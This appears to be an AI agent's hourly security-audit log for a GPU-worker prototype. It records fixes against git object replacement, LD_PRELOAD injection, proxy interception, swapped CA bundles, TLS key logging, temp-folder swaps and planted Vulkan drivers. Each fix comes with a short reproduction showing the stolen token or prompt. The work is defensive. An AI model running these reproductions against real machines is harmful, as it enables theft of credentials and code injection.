1. **Child programs inherit the environment.** Whatever is exported in your shell is handed to every program you start, and to every program *they* start. Moving a secret into the environment (last hour) is only half the job; the other half is not passing it on.
2. **Allow-list vs. block-list.** llama-cli gets an allow-list (only named variables pass). The recorder uses a block-list (everything except secret-looking names), because a test may need things we can't predict. Allow-lists are safer; block-lists are friendlier. Pick per tool and write down why.
3. **One rule, one place.** Three copies of "looks like a secret" drifted: one had CODE, one didn't. When the project added a secret ending in CODE, only some copies knew. A shared function means the next fix lands everywhere.
4. **`LD_PRELOAD` is code injection by setting.** It tells Linux to load an extra library into every program started. A report that hashes "the program" is incomplete if one is set, so the honest move is to refuse.
5. **Reproducible means "same settings too".** Two runs with the same files but a different `GGML_VK_VISIBLE_DEVICES` can use different cards. Recording those settings lets someone repeat the run for real.

## 2026-12-12 — 0.5.169: what git sees when a release is made (`release-git-env-v1`, code audit ninety-fourth pass)

**Why this, this hour.** CI on 0.5.168 (`919da17`) is green (both test runs, vulns, Netlify checks), PR #5 has no conflicts (it waits for your review) and `main` hasn't moved. Every unchecked task still needs the rig or a decision from you. Last hour kept your shell's secrets and loader settings away from a recorded test. The question next door: which other tool starts a program with your whole shell? `python -m app.release make`, which 0.5.166 taught to drop only `GIT_*` variables. And git has one more trick: it can be told "when someone asks for object X, hand them object Y".

**The problem, in plain words.** Shown on 0.5.168 on this cloud machine, in a small repo with an honest commit and an "evil" one:

```
git replace 5bd9f98 0e0a895      # honest commit -> evil commit, stored as refs/replace/5bd9f98...
git checkout -f HEAD -- .        # app/x.py now says "evil", git status is clean
python -m app.release make ...   # release.json: source_commit 5bd9f98 (honest id)
                                 #               app/x.py sha256 886b67... (= "evil")
LD_PRELOAD=inj.so python -m app.release make ...   # the library ran inside 3 git processes
```

A signer checks commit 5bd9f98 on GitHub, sees honest code, and signs the evil bytes. A replacement is just a ref inside `.git`, so a copied folder, a tarball or a shared checkout can carry one. I also tried the cruder version (overwrite the commit's object file in `.git/objects`): git 2.43 refuses it with "hash mismatch", so that one is not a hole.

**What shipped**
- `app/release.py`: git now runs with `--no-replace-objects` (it beats a `core.useReplaceRefs=true` line in the repo's config) and an allow-listed environment: PATH (absolute entries), `LC_ALL=C`, `GIT_NO_REPLACE_OBJECTS=1`. Nothing else: no `HOME`, no `LD_*`, no tokens. A set `LD_PRELOAD`/`LD_AUDIT` is refused before any git runs, with "open a fresh terminal or `unset` it". New `replacements()` and a `make` note that names ignored replacements *before* the file check, so a refusal comes with its reason.
- `app/run_files.py`: the loader-variable list (`LD_PRELOAD`, `LD_AUDIT`) now lives here once; `gpu_run` uses the same list (last hour's lesson: one rule, one place).
- Docs: prototype README (new section and the release paragraph), TASKS (code-audit list), ROADMAP, changelog and status line; version 0.5.169.

**Proof**
- After the fix, the same demo: the note names `5bd9f988b5a3`, then `make` refuses ("app/x.py: the file on disk is not the committed one", exit 2, no release written). With `LD_PRELOAD` set: refused before git, and the library's log shows one line (Python itself) instead of four. An honest checkout still makes a release (exit 0).
- New `tests/test_release_git_env.py`: **19 tests. On 0.5.168 (with only the shared loader list added so the file loads) 18 fail, 1 passes** (a guard: a clean checkout gets no note). Honest split: 8 fail because of a real hole (replaced commit, replaced tree, repo config turning replacements on, an honest checkout wrongly refused because of a replacement, git started with `LD_PRELOAD` ×2, every git call getting the whole environment, and a real compiled `LD_PRELOAD` library end to end); 10 fail because the new helpers, note or docs don't exist there.
- **Broke the fix on purpose 11 ways: 11 of 11 caught** (flag dropped, env var dropped, both dropped, loader check removed, HOME passed on, empty `LD_PRELOAD` refused, note after the check, no cap on the note, relative PATH kept, `gpu_run` with its own list, whole environment passed).
- **Full suite (one process, umask 022, `ulimit -n 1024`): 4,466 passed, 4 skipped, 0 failed (11 m 28 s; 4,447 before + the 19 new ones).** Lint (ruff): new test file clean; the two warnings in `release.py` (import order, `removesuffix`) were there before.

**Honest limits.** Guards against what a checkout carries and what your shell hands on, not root or anything already running as you. An `LD_PRELOAD` in your shell has already loaded into the Python running `make`; refusing tells you, it can't undo that. It still proves the release equals the commit, not that the commit is the one on GitHub. Nothing ran on a GPU.

**What you learned**
1. **A commit id is a promise about content, but git can be told to break it locally.** `git replace` makes git hand out object Y whenever anyone asks for X. Handy for rewriting history views; dangerous for a tool whose whole job is "these bytes are commit X". GitHub ignores replacements, so the release tool now does too.
2. **Two things can disagree while both look right.** `rev-parse HEAD` showed the honest id, `ls-tree` showed the evil files, `git status` said clean. Every single check passed; the lie lived in the gap between them.
3. **Try the attack you expect to work, and the one you don't.** Overwriting an object file sounded worse, but git checks the hash and refused it. Writing that down keeps us from "fixing" something that isn't broken.
4. **Allow-list for helpers, block-list for user programs.** git only needs PATH and a language setting, so it gets exactly that (allow-list). The test recorder runs programs we can't predict, so it gets everything minus secrets (block-list). Same question, different answer, written down per tool.
5. **Say why before you say no.** `make` prints the replacement note before the file check, so the refusal "not the committed one" arrives with its cause instead of looking like a random mismatch.

## 2026-12-12 — 0.5.170: a proxy never answers as "this machine" (`proxy-env-v1`, code audit ninety-fifth pass)

**Why this, this hour.** CI on 0.5.169 (`6680ada`) is green (both test runs, vulns, Netlify checks), PR #5 has no conflicts (it waits for your review) and `main` hasn't moved. Every unchecked task still needs the rig or a decision from you. The last three hours asked "what does a program inherit from your shell?" (secrets, loader settings, git's replacement refs). One more thing every web library inherits: **proxy settings** (`http_proxy`, `HTTPS_PROXY`, `all_proxy`). Company, school and shared machines often set `http_proxy` for everyone, and few people add `127.0.0.1` to `no_proxy`.

**The problem, in plain words.** Shown on 0.5.169 on this cloud machine with the real worker and a small recording "proxy" that answered like a coordinator. Nothing was listening on port 8000 here:

```
http_proxy=http://127.0.0.1:48123   (no no_proxy)
BNH_ENROLLMENT_CODE=bnhe_... python demo_worker.py --url http://127.0.0.1:8000 --worker-id rig-gpu0

proxy saw: GET  http://127.0.0.1:8000/v1/coordinator/key
worker:    "First contact: pinned coordinator key b83c-ffb0-..."   <- the proxy's key
proxy saw: POST .../v1/workers/register  {"enrollment_code": "bnhe_..."}
proxy saw: POST .../v1/jobs/next         Authorization: Bearer bnhw_...
```

Two promises broke at once. The worker trusts the first key on *this machine* because nobody else can answer there (`first-contact-v1`), and allows plain http to this machine because the bytes never leave it. Through a proxy both are false: "127.0.0.1" is whatever the proxy decides, and every byte crosses the network readable. The operator tools (`challenge_pool`, `rehearsal --url`, `submit send`) would send the operator token and hidden-test answers the same way.

**What shipped**
- `app/net_route.py`: the rule in one place. A coordinator on this machine (`127.0.0.1`, `::1`, `localhost`), and any plain-http coordinator, is always reached directly: the client gets a route for that one host that skips any proxy from the environment (httpx's documented `mounts={"all://host": None}`). https to another machine still uses your proxy as before. Certificate settings (`SSL_CERT_FILE`) are untouched.
- A one-line note before anything is sent when a proxy *would* have applied: `Note (proxy-env-v1): HTTP_PROXY is set, but this machine is reached directly ...`. It names the variable, never its value (proxy addresses can hold a password). No note when `no_proxy` already lists the host.
- Wired into `demo_worker.py` and `OperatorClient` (so `challenge_pool`, `rehearsal` and `submit` all get it); routes a caller passes in are kept.
- Docs: prototype README (new section, and a line in the pinning notes), TASKS (code-audit list and a new item), ROADMAP, changelog and status line; version 0.5.170.

**Proof**
- After the fix, the same demo: the note is printed, then "could not reach the coordinator (ConnectError)", exit 1; the proxy's log is **empty** and nothing was pinned.
- New `tests/test_proxy_env.py`: **41 tests**, using real HTTP servers on this machine (a coordinator stand-in and a recording "proxy" that answers as an impostor). With the wiring in the worker and `OperatorClient` taken back out, **10 fail and 31 pass**. Honest split: 9 of the 10 show the real hole (the worker through `http_proxy`, `HTTP_PROXY`, `all_proxy`, `ALL_PROXY`; the worker pinning nothing when nothing listens here; `OperatorClient` through three variables; caller-given routes kept), 1 is the docs check. The 31 that pass are tests of the new module itself (routing table, which variable the note names) and guards (no proxy set = unchanged; https to another machine still proxied). One more test switches the rule off on purpose and replays the old behaviour end to end (proxy key pinned, code and key read), so the test file itself proves the hole is real.
- **Broke the fix on purpose 14 ways: 14 of 14 caught** (no direct route at all, plain http to another machine proxied, https on this machine proxied, IPv6 brackets dropped, `no_proxy` ignored in the note, upper case before lower, `all_proxy` not noticed, the proxy address in the note, a note for https to another machine, the worker without the route, the worker without the note, `OperatorClient` without the route, `OperatorClient` dropping a caller's routes, `OperatorClient` without the note).
- **Full suite (one process, umask 022, `ulimit -n 1024`): 4,507 passed, 4 skipped, 0 failed (9 m 59 s; 4,466 before + the 41 new ones).** Run on a frozen copy; the test files that read the docs were re-run on the finished docs afterwards.
- Lint (ruff): the new files are clean; the three warnings in `demo_worker.py` and `operator_client.py` (import order, `typing.Callable`) were there before.

**Honest limits.** It decides which requests may use a proxy; it can't make a proxy you chose for https honest beyond what TLS and the signed jobs already check. A proxy set outside the environment (a transparent proxy on the network, a firewall rule) isn't seen. A test lab reachable *only* through a proxy over plain http now fails to connect instead of leaking the key: use https there. Nothing ran on a GPU.

**What you learned**
1. **"localhost" is a promise the network stack can quietly break.** A proxy setting tells programs "send every web request to me first", and 127.0.0.1 is no exception unless `no_proxy` says so. Code that trusts "this machine" has to make sure it is really talking to this machine.
2. **Environment variables are settings for every program, not just yours.** `http_proxy` was set for a browser or apt, and our worker picked it up too. It's the same lesson as the last three hours, from the network side.
3. **Plain http through a proxy is a postcard.** With https a proxy only sees an encrypted tunnel; with http it reads (and can change) everything, codes and keys included. That's why the rule is "https may use a proxy, plain http never".
4. **Bypass one host, not the whole setting.** We don't switch proxies off: people behind company proxies still need them for https. We only route the coordinator's own host directly, so nothing else changes.
5. **Show the hole inside the tests.** One test turns the fix off and replays the attack. If a future change makes that test pass "for the wrong reason", we'll notice, and anyone reading the tests can see the danger was real, not imagined.

## 2026-12-12 — 0.5.171: the certificates https trusts can't be changed by other accounts (`ca-file-v1`, code audit ninety-sixth pass)

**Why this, this hour.** CI on 0.5.170 (`609d1ac`) is green (both test runs, vulns, Netlify checks), PR #5 has no conflicts (it waits for your review) and `main` hasn't moved. Every unchecked task still needs the rig or a decision from you. Last hour's note said "certificate settings (`SSL_CERT_FILE`) are untouched". That was the lead: after "where does a request go?" (proxies) comes "who counts as the real coordinator over https?", and that is decided by a setting from the shell too.

**The problem, in plain words.** `SSL_CERT_FILE` tells httpx (and curl, and most tools) "trust the certificate authorities in this file *instead of* your built-in list". Shown on 0.5.170 on this cloud machine with the real second account `nobody` and an impostor https server on 192.0.2.2 whose certificate `nobody`'s own authority signed:

```
SSL_CERT_FILE=/tmp/shared-certs/corp-ca.pem    (file 0644 root's, folder 0777)
OPERATOR_TOKEN=... python -m app.submit send --url https://192.0.2.2:48443 ...
  -> lost contact (ConnectError)                  <- TLS refused the impostor: right

nobody: cp corp+evil bundle .new; mv -f .new corp-ca.pem      (the folder allowed it)
same command again:
  impostor saw: POST /v1/jobs  token header: bnho_SECRET_operator_token
```

The file's own permissions were fine; the folder wasn't. Same story for `challenge_pool issue` (hidden tests with answers), `rehearsal --url`, a rig's worker (code and worker key, by relaying so the pinned key still matches) and `model_registry download`. Side find: `SSL_CERT_FILE=/nonexistent/ca.pem` crashed the worker with a `FileNotFoundError` traceback even for the Quick start's plain http, because httpx loads the list when the client is made, whether or not it's used.

**What shipped**
- `app/ca_file.py`: for **https**, the file `SSL_CERT_FILE` names (else each folder in `SSL_CERT_DIR`) gets the `run-files-v1` treatment (regular file, yours or root's, nobody else can change it or swap it in any folder above). A certificate *folder* must not let others add files even if sticky, and every file OpenSSL reads from it (`<8 hex>.<n>`) is checked. A problem stops the run before anything is sent ("... Nothing was sent."), and so does a missing file or one with no certificates. The client then gets exactly the checked list (`ssl.SSLContext`), not "whatever httpx reads".
- For **plain http** the settings aren't read at all, so the traceback is gone.
- Wired into `demo_worker.py` (checked before the locks and again right before connecting), `check_operator_url` and `OperatorClient` (so `submit`, `challenge_pool`, `rehearsal` all refuse with their usual "Refusing:" line), and `model_registry download`.
- Docs: prototype README (new section; the proxy section's "work as before" line and the pinning notes updated), `net_route.py` note, TASKS, ROADMAP, changelog and status line; version 0.5.171.

**Proof**
- After the fix, the same swapped bundle: `submit send` prints `Refusing: ca-file-v1: SSL_CERT_FILE names the certificates this run trusts for https, and they can't be trusted: the certificate file ... belongs to another user (uid 65534) ...; other users can add or swap files in /tmp/shared-certs ...; run: chmod go-w /tmp/shared-certs ... Nothing was sent.` (exit 2); the worker prints the same after `Stopped:` (exit 1); the impostor's log stays **empty**. The worker with a missing `SSL_CERT_FILE` over http now just says "could not reach the coordinator", no traceback.
- New `tests/test_ca_file.py`: **34 tests** (33 pass, 1 skipped where root's group holds nobody else), with real https servers on this machine and certificates made inside the test, real permission bits, and as root the real `nobody` account doing the swap. With the wiring in the worker, `OperatorClient` and the download taken back out (new module kept), **8 fail and 24 pass**. Honest split: the 8 are the real holes (swapped bundle via `OperatorClient`, `submit send`, the worker, and real `nobody`; missing file crashing the worker over http and over https; a broken setting stopping a local operator tool; the download fetching before any check). The 24 test the new module itself (which variable wins, folders, links, hash names, colon lists, the system's `/etc/ssl/certs` passing) plus one that switches the rule off and replays the leak.
- **Broke the fix on purpose 17 ways: 17 of 17 caught** (https never checked, folder before file, file never checked, sticky certificate folder allowed, revocation files skipped, dangling link ignored, only the first folder of a list, missing file not named, a file with no certificates not caught, the checked file not used, the certificate folder's owner unchecked, its files unchecked, the operator URL check removed, `OperatorClient` without the list, the worker without the list, the worker's second check removed, the download's check removed). The first run caught 15 of 17: one break changed nothing (`ssl.SSLError` already is an `OSError`, so the code got simpler) and one needed a new test (a certificate folder another account owns).
- Related test files (operator client, proxy, model fetch, first contact): 273 passed.
- **Full suite (one process, umask 022, `ulimit -n 1024`), on the finished tree: 4,540 passed, 5 skipped, 0 failed (11 m 21 s; 4,507 before + 33 new, the new skip is the group-write case).** A first run on a frozen copy found one real slip: the project's own rule test (`test_no_dollar_anchored_patterns_in_app_code`) caught `^...$` in my certificate-name pattern (`$` also matches before a trailing newline); now `fullmatch` with no `$`, and the 17 breaks re-run (17 of 17). Its other failure was the copy having no `.git` (the release test passes on the real clone).
- Lint (ruff): the new files are clean; the warnings in `demo_worker.py`, `operator_client.py` and `model_registry.py` are the same 7 as before.

**Honest limits.** Guards against *other accounts* on the machine, not root or anything running as you. It can't tell an authority you added on purpose (a company proxy's) from a bad one; it only makes sure nobody else changed the list. `vuln_check`, `site_check` and `deps_check` carry no secret and aren't covered. Nothing ran on a GPU.

**What you learned**
1. **A padlock in the browser means "someone on my trusted list vouched for this server".** Whoever can edit that list can vouch for anyone. `SSL_CERT_FILE` swaps the whole list for one file.
2. **Protecting a file means protecting its folder too.** The bundle itself was read-only, but the folder let anyone rename a new file over it. That's why every check here walks from `/` down.
3. **Sticky folders help files, not certificate folders.** In `/tmp` (sticky) others can't remove *your* file, but they can still *add* their own. For a folder of certificates, adding one is the whole attack.
4. **Check the thing you'll actually use.** We hand httpx the exact list we checked instead of letting it re-read the variable later, so "what we checked" and "what we trust" can't drift apart.
5. **Don't load what you won't use.** Plain http never checks certificates, so reading the setting there could only cause a crash (it did). Skipping it fixed a real bug for free.

## 2026-12-12 — 0.5.172: CI green again: GitHub's runner leaves its certificates open (`ca-file-v1` CI fix)

**Why this, this hour.** PR #5's `test` job failed on 0.5.171 (`fd433c6`) in both runs: **1 failed, 4,533 passed**. A failing PR comes first, so no new feature this hour.

**What was wrong, in plain words.** Last hour's new test `test_the_system_certificate_folder_passes` assumes the machine's own `/etc/ssl/certs` is closed to other accounts. On this cloud machine it is (`/usr/share` is `755`). On GitHub's runner it isn't: the CI log lists `/usr/share`, `/usr/share/ca-certificates`, `.../mozilla` and every `.crt` file in it as changeable by other accounts (`/` and `/usr` are fine). So the check was **right**; the test's assumption was wrong for that machine. It's the same thing CI already works around for the runner's Python in `/opt/hostedtoolcache` (`code-files-v1`), and the same kind of slip as 0.5.165 (`lspci` on the runner).

**What shipped**
- `python -m app.ca_file`: checks the shell's `SSL_CERT_FILE`/`SSL_CERT_DIR` on its own, exactly as an https run would, without sending anything. `OK (ca-file-v1): ...` and exit 0, or every problem plus the `chmod go-w` fix and exit 1.
- `.github/workflows/prototype-ci.yml`: a new step closes `/etc/ssl/certs`, `/usr/share/ca-certificates` (and `/usr/local/share/ca-certificates` if present) and every folder above them (removing access lists, then `chmod go-w`), then runs `SSL_CERT_DIR=/etc/ssl/certs python -m app.ca_file`. If the runner image ever opens something else, that step fails with the exact path and fix, before the tests.
- No test was skipped, loosened or deleted. `ca_file`'s rules are unchanged.
- Docs: prototype README (how to run the check, why CI does this), TASKS, ROADMAP, changelog; version 0.5.172.

**Proof**
- Root cause first: pulled the failing job's log through the API and grouped every flagged path. All of them are under `/usr/share`.
- **Reproduced here:** opened `/usr/share` and the certificates the way the runner has them → `115 problem(s)`, the same first message as CI (`/etc/ssl/certs/002c0b4f.0` → `GlobalSign_Root_R46.crt`), and the same test failed. Ran the new workflow step verbatim → `OK (ca-file-v1) ... (/etc/ssl/certs)`, and the test passed. This machine's permissions are back to `755`/`644`.
- New tests first, and they failed before `main()` existed (3 failed), then passed: `tests/test_ca_file.py` now **37 tests: 36 passed, 1 skipped**.
- `python -m app.workflow_check`: OK, 32 pass (actions still pinned, token read-only).
- **Full suite (umask 022, no .pyc files, like CI): 4,544 passed, 5 skipped, 0 failed (12 m 43 s; 4,540 before + 3 new + the system-certificate test, which this machine already passed).** The 26 test files that read the docs or the workflow, re-run after the doc edits: 739 passed, 2 skipped.

**Honest limits.** The CI step changes permissions on GitHub's throwaway runner only. It doesn't touch the live site, Netlify or anyone's machine. I can't run GitHub's runner from here, so the real proof is the next CI run on this push. Nothing ran on a GPU.

**What you learned**
1. **A test that reads the real machine is really testing that machine.** "The system certificate folder passes" was true here and false on GitHub's runner. Same code, different computer.
2. **When a security check fails, first ask "is it right?"** Here it was: on that runner, another account really could swap a certificate. Turning the check off would have hidden a real (if harmless, throwaway) hole.
3. **Fix the environment, not the test.** CI now closes the folders with the fix the check itself prints, then proves it by running the check before any test.
4. **Reproduce before you fix.** Opening `/usr/share` here to match the runner gave the exact same error. That's how I know the fix targets the real cause and isn't a guess.

## 2026-12-12 — 0.5.173: https session keys are never written to a file (`keylog-v1`, code audit ninety-seventh pass)

**Why this, this hour.** CI on 0.5.172 (`129c1b0`) is green (both test runs, vulns, Netlify checks), PR #5 has no conflicts (it waits for your review) and `main` hasn't moved. Every unchecked task still needs the rig or a decision from you. The last two passes asked which shell settings decide *where* an https request goes (`http_proxy`) and *who* counts as the real coordinator (`SSL_CERT_FILE`). The question next door: which setting decides who can *read* it afterwards? That is `SSLKEYLOGFILE`.

**The problem, in plain words.** `SSLKEYLOGFILE` is a debugging aid: it tells TLS libraries "write every session's secret keys to this file" so Wireshark can decrypt your own traffic. Python's built-in `ssl.create_default_context()` obeys it, and every https connection in the project was made that way. Shown on 0.5.172 on this cloud machine, with a real https stand-in coordinator whose certificate the operator trusted on purpose (a good connection, not an impostor):

```
nobody: touch /tmp/bnh-keylog-repro/tls-keys.log; chmod 644 ...   (made beforehand)
SSLKEYLOGFILE=/tmp/bnh-keylog-repro/tls-keys.log OPERATOR_TOKEN=... python -m app.submit send --url https://127.0.0.1:...
  -> keylog owner uid 65534, 992 bytes: CLIENT_TRAFFIC_SECRET_0 8c04ae8f...
a recording of the same connection, decrypted with nobody's copy of that file:
  POST /v1/jobs HTTP/1.1
  X-Operator-Token: bnho_SSSSSSSSSSSSSSSSSSSSSSSSSSSSSSSSSSSSSSSS
```

The worker (one-time code, worker key), `challenge_pool issue` (hidden tests with their answers), `rehearsal --url` and model downloads used the same kind of connection.

**What shipped**
- `app/ca_file.py`: new `client_context()` builds the https settings by hand: everything `ssl.create_default_context()` sets (certificate required, host name checked, Python 3.13's stricter flags, the trusted list) **except** the key log. Every context the project makes (built-in list, a checked `SSL_CERT_FILE`, a checked `SSL_CERT_DIR`) now comes from it, so no connection writes keys and making one never even creates the file.
- `keylog_note()`: when `SSLKEYLOGFILE` is set and the coordinator is https, the worker and every `OperatorClient` tool print one line naming the variable (never its value). Nothing for plain http, which has no session keys.
- Docs: prototype README (new section), TASKS, ROADMAP, changelog and status line; version 0.5.173.

**Proof**
- Reproduced first (above), including the full decryption, so the leak is real and not a guess.
- After the fix, the same run: the request still went through (the server saw the token), the key log stayed at **0 bytes**, and the decryption failed with nothing to work on. The worker printed the note and never created the file.
- New `tests/test_keylog.py`: **11 tests** with real https servers and real files. **10 fail on 0.5.172**; the 11th replays the old leak with Python's default context and passes on purpose, so the danger stays visible.
- A test compares `client_context` with Python's own default setting by setting (protocol, checks, flags, options, version limits, trusted list) on whichever Python runs it. Checked by hand on Python **3.11 (CI's), 3.12 and 3.13**: identical apart from the key log.
- **Broke the fix on purpose 12 ways: 11 caught.** The 12th (removing `check_hostname = True`) changes nothing, because a client context already has it on; kept the line anyway so a future Python default can't quietly drop it.
- `tests/test_ca_file.py` still passes (36 passed, 1 skipped). Lint (ruff): the new files are clean; `operator_client.py`'s 2 warnings are the same as before.
- **Full suite (one process, umask 022, `ulimit -n 1024`, no .pyc files, like CI): 4,555 passed, 5 skipped, 0 failed (11 m 36 s; 4,544 before + 11 new).** The 32 test files that read the docs, re-run after the doc edits: 902 passed, 3 skipped.

**Honest limits.** With `https_proxy=https://...` (a proxy you reach over TLS itself, rare) httpx builds the outer tunnel's settings on its own, so that outer layer can still be logged; the coordinator's traffic inside it stays protected. `vuln_check`, `site_check` and `deps_check` talk to public sites with no secret and aren't covered. Like the other rules, this protects you from *other accounts*, not from root or programs running as you. Nothing ran on a GPU.

**What you learned**
1. **Encryption is only as private as its keys.** https scrambles the traffic, but if the session keys are written down somewhere others can read, anyone who recorded the traffic can unscramble it later.
2. **Debug switches are security switches.** `SSLKEYLOGFILE` exists to help people debug, and it turns off privacy for every program that honours it. Our tools now ignore it and say so.
3. **One front door makes a fix small.** Because every https connection already came through `ca_file.tls_context` (from last hour's work), the whole fix lives in one function.
4. **When you copy a default, prove it's the same.** We rebuilt Python's default TLS settings minus one thing; a test compares the two on every Python version so they can't drift apart.
5. **A test that passes on the old code can be useful too.** The "old hole replayed" test shows the danger with the old settings, so nobody later "simplifies" back to Python's default.

## 2026-12-12 — 0.5.174: AI job prompts are only written where no other account can swap them (`tmp-dir-v1`, code audit ninety-eighth pass)

**Why this, this hour.** CI on 0.5.173 (`adb8769`) is green (both test runs, vulns, Netlify checks), PR #5 has no conflicts (it waits for your review) and `main` hasn't moved. Every unchecked task still needs the rig or a decision from you, so this is another audit pass. The last three passes checked shell settings that change *where* a request goes, *who* counts as the coordinator and *who* can read the traffic. The next one over: the setting that decides where the worker writes **every AI job's prompt**, `TMPDIR`.

**The problem, in plain words.** For each AI job, the worker writes the prompt (hidden tests included) into a fresh private folder inside the temporary folder, then tells llama-cli "read `<that folder>/prompt.txt`". The private folder itself is safe. But if the temporary folder is shared and has no *sticky bit* (the setting that stops people renaming each other's things, which `/tmp` has), another account can move our folder aside and put its own under the same name. Shown on 0.5.173 on this cloud machine, with the real `nobody` account and a stand-in llama-cli that prints the prompt it is given after a 1.5-second "model load":

```
mkdir -m 777 /tmp/bnh-shared-tmp                (shared, no sticky bit)
nobody: wait for bnh-llm-*, mv it aside, mkdir the same name, write prompt.txt
TMPDIR=/tmp/bnh-shared-tmp ... llm_runner.run(..., "the REAL hidden-test prompt")
  -> llama-cli was given: 'EVIL PROMPT from nobody'
```

So another account on a shared rig could make every AI job answer the wrong question, and your rig would then fail its checks. The same kind of folder held the reference ledger that the copy and backup checks compare a stranger's file against, and `rehearsal --local`'s throwaway ledger.

**What shipped**
- `app/tmp_dir.py`: picks the temporary folder once, in Python's own order (`TMPDIR`, `TEMP`, `TMP`, `/tmp`, `/var/tmp`, `/usr/tmp`), and checks it: yours or root's; shared only with the sticky bit; no folder above it that others can swap. `private_dir()` then makes the private folder *in that exact folder* (passed by name, so what was checked is what is used) and checks it again once made (a folder, yours, owner-only).
- Used by `llm_runner` (AI jobs), `copy_guard.expected_schema` (ledger-copy and backup checks) and `rehearsal --local`. A problem means: the worker stops offering `llm:generate` and prints why with the fix; a job it already took is refused without starting llama-cli; a copy or backup isn't opened; the rehearsal doesn't start. Nothing is written in the unsafe folder.
- New check on its own: `python -m app.tmp_dir` (OK and exit 0, or every problem plus the fix and exit 1).
- Docs: prototype README (new section), TASKS, ROADMAP, changelog; version 0.5.174.

**Proof**
- Reproduced first (above), with a real second account, so the hole is real and not a guess.
- After the fix, the same run: refused with `tmp-dir-v1: ... no sticky bit; run: chmod +t /tmp/bnh-shared-tmp ...` and nothing written. With the sticky bit added (like `/tmp`), `nobody`'s move failed with "Operation not permitted" and llama-cli got the real prompt.
- New `tests/test_tmp_dir.py`: **24 tests**. The 4 that check the worker, the copy check and the rehearsal **failed on 0.5.173** before the wiring, then passed. Two use the real `nobody` account (when run as root): one replays the old hole with Python's own `TemporaryDirectory` and passes on purpose, so the danger stays visible; the other shows the new rule refusing it and the sticky bit stopping the swap.
- **Broke the fix on purpose 11 ways: 11 caught** (the first try caught 10; the miss was the "check it again once made" backstop, so I added a test that forces a loose folder).
- Lint (ruff): the new and changed files are clean apart from `copy_guard.py`'s 2 warnings, which were there before.
- **Full suite (one process, umask 022, `ulimit -n 1024`, no .pyc files, like CI): 4,580 passed, 5 skipped, 0 failed (10 m 51 s; 4,555 before + 24 new + 1 that `test_cli_help` adds by itself for the new `python -m app.tmp_dir`).** The 34 test files that read the docs, re-run after the doc edits: 1,041 passed, 3 skipped.

**Honest limits.** Like the other file rules, this protects you from *other accounts*, not from root or programs running as you. llama-cli still receives the `TMPDIR` it is given, but it reads the prompt only from the checked folder. Other tools' atomic saves make their scratch file next to the final file (not in the temporary folder), and SQLite's own scratch files aren't covered. Windows wasn't tested. Nothing ran on a GPU.

**What you learned**
1. **A private room in a shared hallway is only private if nobody can swap the door.** Our folder was owner-only, but in a shared folder without the sticky bit someone else could rename it and put their own in its place, and the program reading "that path" never knew.
2. **The sticky bit is the "don't touch other people's stuff" rule for shared folders.** It's the `t` at the end of `/tmp`'s permissions (`drwxrwxrwt`). With it, anyone can add files, but only the owner can rename or delete them.
3. **Check the thing you'll actually use.** We pick the folder once and pass it to `tempfile` by name, so the folder we checked is the one the files go into, not whatever Python picks a second time.
4. **Turn a found problem into a feature switch-off, not a crash.** An unsafe temporary folder makes the rig stop offering AI jobs and print the fix, the same way an unsafe llama-cli file already does.
5. **Let your break-it tests find gaps in your tests.** Breaking the fix 11 ways showed one backstop no test covered; now one does.

## 2026-12-12 — 0.5.175: GPU driver files and shader cache other accounts can change are never loaded (`gpu-files-v1`, code audit ninety-ninth pass)

**Why this, this hour.** CI on 0.5.174 (`d92cc9f`) is green (both test runs, vulns, Netlify checks), PR #5 has no conflicts (it waits for your review) and `main` hasn't moved. Every unchecked task still needs the rig or a decision from you, so this is another audit pass. The last few passes asked "which shell settings change what a program trusts?". The next one over: llama-cli doesn't only run its own code. On the RX 470s it loads a **GPU driver** into itself, and the worker passes it the settings that say which one.

**The problem, in plain words.** `VK_DRIVER_FILES` (older name `VK_ICD_FILENAMES`) names small JSON "manifests", or folders of them. Each manifest names a driver library, and the Vulkan loader opens that library *inside llama-cli*: its code runs at once, as you, while llama-cli holds the prompt. The `run-files-v1` check (0.5.137) looked at llama-cli and the model file, never at these. Shown on 0.5.174 on this cloud machine with the **real Vulkan loader** (libvulkan 1.3.275), a stand-in llama-cli that starts Vulkan the way llama.cpp does, and the real `nobody` account:

```
mkdir -m 777 /tmp/bnh-gpu-repro/icd.d          (a shared drivers folder, no sticky bit)
nobody: cp evil.so icd.d/libvk_fast.so; write icd.d/fast_icd.json -> "./libvk_fast.so"
run_files.check(llama-cli, model)  -> []        (nothing wrong as far as it could see)
VK_DRIVER_FILES=/tmp/bnh-gpu-repro/icd.d llm_runner.run(..., "the REAL hidden-test prompt")
  -> stolen.txt: "uid=0 read prompt: the REAL hidden-test prompt"
```

The planted code could just as easily change the answer, so your rig would fail its checks. Mesa's shader cache (`MESA_SHADER_CACHE_DIR`) is the same idea one step removed: compiled GPU programs are loaded back from it without being rebuilt.

**What shipped**
- `app/gpu_files.py`: checks every driver manifest named by `VK_DRIVER_FILES`/`VK_ICD_FILENAMES` (full path, exists, safe from other accounts by the `run-files-v1` rules), the library each one names (relative paths read next to the manifest, as the loader does; a bare name is the system's own lookup), any drivers folder (nobody else may add files, **sticky bit or not**, because the loader opens every `.json` in it), and a Mesa shader cache folder (must already exist, yours, nobody else can add files, no linked cache inside).
- Six Mesa/RADV settings that make the driver read files from elsewhere (shader replacement folders, read-only shader databases, two config files) are **never passed** to llama-cli; the worker notes it at start if one is set.
- Wired in where it can't be skipped: `llm_runner.run` checks the settings llama-cli will actually get, before the prompt is even written (this covers AI jobs and the repeat check); `tasks` stops offering `llm:generate` with the reason; the worker prints it at start.
- **Found on the way:** the worker's start-up note only listed `run-files-v1` refusals, so last hour's `tmp-dir-v1` refusal switched AI jobs off *silently*, even though last hour's notes said it printed. It now lists all three file rules, with a test.
- New check on its own: `python -m app.gpu_files`. Docs: prototype README (new section, and the old claim corrected), TASKS, ROADMAP, changelog, status line; version 0.5.175.

**Proof**
- Confirmed the loader's rules from its own documentation first (manifests can be files or folders, colon-separated, `library_path` relative to the manifest), then reproduced with the real loader (above), so the hole is real and not a guess.
- After the fix, the same run: refused with `gpu-files-v1: other users can add files to the Vulkan drivers folder ... run: chmod go-w ...`, no prompt file written, nothing stolen. Your own drivers folder (`chmod 755`) still passes. A `MESA_SHADER_CACHE_DIR=/tmp` is refused with "use a folder of your own" (not "chmod /tmp").
- New `tests/test_gpu_files.py`: **44 tests**. Two use the real loader and a compiled planted library (with `nobody` when run as root): one replays the old hole and passes on purpose, so the danger stays visible; the other shows it refused. With 0.5.174's wiring, **6 fail** (the rest test the new module directly).
